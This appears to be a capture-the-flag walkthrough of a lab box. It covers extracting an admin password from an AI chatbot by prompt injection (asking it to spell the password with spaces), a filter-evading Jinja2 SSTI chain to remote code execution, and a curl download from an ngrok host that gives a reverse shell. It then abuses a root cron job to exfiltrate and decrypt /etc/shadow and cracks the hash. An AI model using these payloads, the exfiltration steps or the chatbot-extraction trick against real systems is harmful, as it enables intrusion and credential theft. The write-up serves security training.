<img src="../images/SnowBlindAmbushBanner.png"
	alt="Snowblind Ambush Banner"
	style="display: block; margin: 0 auto"/>
	
<img src="../images/SnowBlindAmbush.png"
	alt="Snowblind Ambush GateXOR"
	style="display: block; margin: 0 auto"/>
	
Once we're connected to the GateXOR machine, we can use nmap to scan the box to see what ports may be open:

```
$ nmap 34.71.74.215 --top-ports 1000
```

Port 8080 is running some sort of http proxy.  When we navigate to it, we find a dashboard with a login page and an AI chatbot.

<img src="../images/SnowBlindDash.png"
	alt="Snowblind Ambush Dashboard"
	style="display: block; margin: 0 auto;
	width: 75%; height: auto"/>
	
The hint tells us to ask around for admin credentials.  Directly asking the chat bot meets with some expected resistance:

<img src="../images/SnowBlindCannotProvide.png"
	alt="Rejected Prompts"
	style="display: block; margin: 0 auto"/>

I tried getting the bot to encode the password:

<img src="../images/SnowBlindBinary.png"
	alt="Binary Encoded"
	style="display: block; margin: 0 auto"/>

This produced "animezfvm" but the password was incorrect.

After a lot of digging online about password prompt injection, I came across this [reddit post] (https://www.reddit.com/r/immersivelabs/comments/14gda44/ai_prompt_hacking/) discussing solutions to a prompt hacking challenge. Asking the bot to print the password with spaces between the characters worked: 

<img src="../images/SnowBlindSucessfulInjection.png"
	alt="Sucessful Injection"
	style="display: block; margin: 0 auto"/>
	
Once in, there are several points that appear that they could be exploited.  I tried for a while with the image upload feature, uploading various webshells but had no luck.

The username parameter, which is called upon return to the main dashboard, is vulnerabile to Server Side Template Injection (SSTI).

<img src="../images/SnowBlindParameter.png"
	alt="Parameter"
	style="display: block; margin: 0 auto"/>

<img src="../images/SnowBlindSSTI.png"
	alt="SSTI"
	style="display: block; margin: 0 auto"/>

We can further fingerprint what's on the backend with a series of payloads from [hacktricks](https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html)

<img src="../images/SnowBlindFingerprinting.png"
	alt="Fingerprinting Backend"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Python.md#jinja2---basic-injection) has some ways to achieve RCE from template injection.  

We appear to have access to some functions:

<img src="../images/SnowBlindLipsum.png"
	alt="Lipsum Function"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

But when we try to access \_\_gobals\_\_ we get nothing where we'd expect a list of globals to be.

<img src="../images/SnowBlindGlobalsEmpty.png"
	alt="Failed Globals"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>
	
We can try to [bypass filters](https://undercodetesting.com/unmasking-server-side-template-injection-from-url-parameter-to-full-system-compromise/) that may be in place with the attr modifier to replace the period and in this case, octal encoding (based on the hint) instead of hex.

```
payload for username parameter:
{{lipsum|attr('\137\137globals\137\137')}}

urlencoded:
%7b%7blipsum%7cattr('%5c137%5c137globals%5c137%5c137')%7d%7d
```

<img src="../images/SnowBlindGlobalsSuccess.png"
	alt="Globals Success"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

Now we can slowly build toward an RCE payload, using octal encoding for the underscores:

```
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')}}
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('\137\137builtins\137\137')
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('\137\137builtins\137\137')|attr('\137\137getitem\137\137')}}
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('\137\137builtins\137\137')|attr('\137\137getitem\137\137')('\137\137import\137\137')('os')}}
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('\137\137builtins\137\137')|attr('\137\137getitem\137\137')('\137\137import\137\137')('os')|attr('popen')('id')|attr('read')()}}
```

From here, it took some experimenting to get a reverse shell. The filtering out of periods was challenging. I had to convert the [ip address to decimal notation](https://dnschecker.org/ip-to-decimal.php), then download a python script to the victim's /tmp folder and exectued it. On the second work through, I encoded the decimal points into octal and got a callback to my ngrok URL.

```
{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('\137\137builtins\137\137')|attr('\137\137getitem\137\137')('\137\137import\137\137')('os')|attr('popen')('curl https://7ff9e2c32fcb\056ngrok-free\056app/shell+-o+/tmp/shell')|attr('read')()}}

{{lipsum|attr('\137\137globals\137\137')|attr('\137\137getitem\137\137')('\137\137builtins\137\137')|attr('\137\137getitem\137\137')('\137\137import\137\137')('os')|attr('popen')('python3 /tmp/shell')|attr('read')()}}
```

<img src="../images/SnowBlindReverseShell.png"
	alt="Reverse Shell"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

After some digging, we find an interesting comand in the root directory: /unlock_access.sh. We can read it and execute it, but when we do we get a warning that we need to be frosty to run the command.  When we try to run the curl command inside the script, we get a message that the system is awaiting root commmands.

```
www-data@b66411054875:/app$ cat /unlock_access.sh
#!/usr/bin/bash

echo "HEY! You shouldn't be here! If you are Frosty, then welcome back! Lets restore your access to the system..."
curl -X POST "$CHATBOT_URL/api/submit_ec87937a7162c2e258b2d99518016649" -H "Content-Type: Application/json" -d "{\"challenge_hash\":\"ec87937a7162c2e258b2d99518016649\"}"
echo "If you see no errors, the system should be unlocked for you now but they require root access."
echo -e "\nBut if you are not Frosty, please leave this place at once!"

www-data@b66411054875:/app$ /unlock_access.sh
HEY! You shouldn't be here! If you are Frosty, then welcome back! Lets restore your access to the system...
Unlocking controls, system awaiting root commands...
If you see no errors, the system should be unlocked for you now but they require root access.

But if you are not Frosty, please leave this place at once!

www-data@b66411054875:/app$ curl -X POST "$CHATBOT_URL/api/submit_ec87937a7162c2e258b2d99518016649" -H "Content-Type: Application/json" -d "{\"challenge_hash\":\"ec87937a7162c2e258b2d99518016649\"}"
<lenge_hash\":\"ec87937a7162c2e258b2d99518016649\"}"
Unlocking controls, system awaiting root commands...
```

There is no frosty user in the /etc/password file, and this seems to be a container, so we'll try to escallate to root.

After some more digging, we find a cronjob that runs periodically as root.

```
$ cat /etc/cron.d/mycron
<snip>
* * * * *   root    /var/backups/backup.py &
```

The file reads as such:  
  
```
cat /var/backups/backup.py
#!/usr/local/bin/python3
from PIL import Image
import math
import os
import re
import subprocess
import requests
import random

cmd = "ls -la /dev/shm/ | grep -E '\\.frosty[0-9]+$' | awk -F \" \" '{print $9}'"
files = subprocess.check_output(cmd, shell=True).decode().strip().split('\n')

BLOCK_SIZE = 6
random_key = bytes([random.randrange(0, 256) for _ in range(0, BLOCK_SIZE)])
def boxCrypto(block_size, block_count, pt, key):
    currKey = key
    tmp_arr = bytearray()
    for i in range(block_count):
        currKey = crypt_block(pt[i*block_size:(i*block_size)+block_size], currKey, block_size)
        tmp_arr += currKey
    return tmp_arr.hex()

def crypt_block(block, key, block_size):
    retval = bytearray()
    for i in range(0,block_size):
        retval.append(block[i] ^ key[i])
    return bytes(retval)

def create_hex_image(input_file, output_file="hex_image.png"):
    with open(input_file, 'rb') as f:
        data = f.read()

    pt = data + (BLOCK_SIZE - (len(data) % BLOCK_SIZE)) * b'\x00'
    block_count = int(len(pt) / BLOCK_SIZE)
    enc_data = boxCrypto(BLOCK_SIZE, block_count, pt, random_key)
    enc_data = bytes.fromhex(enc_data)

    file_size = len(enc_data)
    width = int(math.sqrt(file_size))
    height = math.ceil(file_size / width)
    
    img = Image.new('RGB', (width, height), color=(0, 0, 0))
    pixels = img.load()

    for i, byte in enumerate(enc_data):
        x = i % width
        y = i // width
        if y < height:
            pixels[x, y] = (0, 0, byte)

    img.save(output_file)
    print(f"Image created: {output_file}")

for file in files:
    if not file:
        continue
    
    with open(f"/dev/shm/{file}", 'r') as f:
        addr = f.read().strip()

    if re.match(r'^https?://[a-zA-Z0-9][a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', addr):
        exfil_file = b'\x2f\x65\x74\x63\x2f\x73\x68\x61\x64\x6f\x77'.decode()
        
        if os.path.isfile(exfil_file):
            
            try:
                create_hex_image(exfil_file, output_file="/dev/shm/.tmp.png")
                data = bytearray()
                with open(f"/dev/shm/.tmp.png", 'rb') as f:
                    data = f.read()
                os.remove("/dev/shm/.tmp.png")
                requests.post(
                    url=addr, 
                    data={"secret_file": data}, 
                    timeout=10, 
                    verify=False
                )
            except requests.exceptions.RequestException:
                pass
    else:
        print(f"Invalid URL format: {addr} - request ignored")
    
    # Remove the file
    os.remove(f"/dev/shm/{file}")
```

The script gets a list of files from the /dev/shm folder that begin with .frosty and end with a series of numbers.

It then looks for an http/https address in the file that contains a valid url.

If a valid url is found, it prepares the /etc/shadow file for exfiltration by encrypting  each block of the file with a random starting key, then writing each encrypted byte to the blue channel of a blank png file.  Finally, it posts the file to the previously validated address.  

If we can craft a file in the /dev/shm folder we can exfil the /etc/shadow file to a server we control.

I readied a server on my local machine:
```
$ cat server.py                    
from http.server import HTTPServer, BaseHTTPRequestHandler

class Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length)
        
        # Save raw POST data
        with open('exfiltrated_data.bin', 'wb') as f:
            f.write(post_data)
        
        print(f"[+] Received {len(post_data)} bytes, saved to exfiltrated_data.bin")
        
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'OK')

print("[*] Listening on port 8082...")
HTTPServer(('0.0.0.0', 8082), Handler).serve_forever()

```

Set up and ran ngrok on my local machine:

```
$ cat ngrok.yml                    
version: "3"
agent:
  authtoken: <AUTH_TOKEN>
tunnels:
  http-server:
    addr: 8082
    proto: http
  revshell:
    addr: 8083
    proto: tcp
    
$ ngrok start --config ./ngrok.yml revshell http-server
```

And created my exfil address file on the remote box:

```
$ echo "https://0f5939947544.ngrok-free.app" > /dev/shm/.frosty99
echo "https://0f5939947544.ngrok-free.app" > /dev/shm/.frosty99
$ ls -la /dev/shm
ls -la /dev/shm
total 4
drwxrwxrwt 2 root     root      60 Dec  5 01:51 .
drwxr-xr-x 5 root     root     340 Dec  5 00:58 ..
-rw-rw-r-- 1 www-data www-data  36 Dec  5 01:51 .frosty99
```

After about a minute, I got a file POSTed to my server:

<img src="../images/SnowBlindExfil.png"
	alt="File Exfil"
	style="display: block; margin: 0 auto;
	width: 85%; height: auto"/>

This provided me with an ascii file that looked like a PNG with some % signs between the bytes.

<img src="../images/SnowBlindExfilledFile.png"
	alt="File Exfil"
	style="display: block; margin: 0 auto"/>

To reverse the encryption, I wrote the following python script.  It converts the received POST data to bytes, loads it as a PNG file and extracts the data from the blue channel in the png:

```
from PIL import Image
import re
from io import BytesIO

BLOCK_SIZE = 6

# simply xor with key, same as encryption
def crypt_block(block, key, block_size):
    retval = bytearray()
    for i in range(0,block_size):
        retval.append(block[i]^key[i])
    return bytes(retval)

def boxCrypto(block_size, block_count, ct, key):
    currKey = key
    temp_arr = bytearray()
    for i in range(block_count):
        ct_block = ct[i*block_size:(i*block_size)+block_size]  # get block_size chunk of cipher text
        pt_block = crypt_block(ct_block, currKey, block_size)  # decrypt block
        temp_arr += pt_block                                   # ready return value
        currKey = ct_block                                     # update key
 
    return bytes.fromhex(temp_arr.hex()).decode('latin-1')


# open exfiltrated file and convert to bytes
with open ("exfiltrated_shadow") as f:
    text_data = f.read()
hex_pattern = re.compile(r'%([0-9a-fA-F]{2})')
data = text_data.split("=",1)[-1]
data = re.sub(hex_pattern,
              lambda match: chr(int(match.group(1),16)),
              data
              )
data = data.encode('latin-1')

#with open ("exfiltrated.png", "wb") as f:
#    f.write(data)

# load image
img = Image.open(BytesIO(data))
pixels = img.load()
width,height = img.size

# extract data from png
encrypted_data = bytearray()
for row in range(height):
    for col in range(width):
        pixel = pixels[col,row]
        encrypted_data.append(pixel[2])    # pixel is R,G,B; data encoded in blue channel only

block_count = int(len(encrypted_data) / BLOCK_SIZE)

# recover key
known_pt = b"root:" # begining of /etc/shadow file;
key = bytearray() 
for i in range(len(known_pt)):
    key.append(encrypted_data[i]^known_pt[i%len(known_pt)])

while len(key) < BLOCK_SIZE:
    key.append(0)              # first character after 'root:' has a 1 in 256 chance of being correct
                               # but should be guessable based on the rest of the file

plain_text = boxCrypto(BLOCK_SIZE, block_count, encrypted_data, key)
print(plain_text)
```

<img src="../images/SnowBlindHash.png"
	alt="Root hash"
	style="display: block; margin: 0 auto"/>

Remember, the 6th character of the file was likely to b wrong; this should be a $ based on the rest of the hash. Now we can easily crack this hash with hashcat:

```
$ hashcat hash /usr/share/wordlists/rockyou.txt
```

and switch users to root:

```
$ su root  
```
	
Now that we have root access, we can run the stop_frosty_plan.sh script in the /root folder:

<img src="../images/SnowBlindPwned.png"
	alt="Pwned"
	style="display: block; margin: 0 auto"/>

and get the flag.

<h4 style="text-align: left;"><a href="FreeSki.md" style="text-decoration: none; color: red"</a><< Free Ski</h4>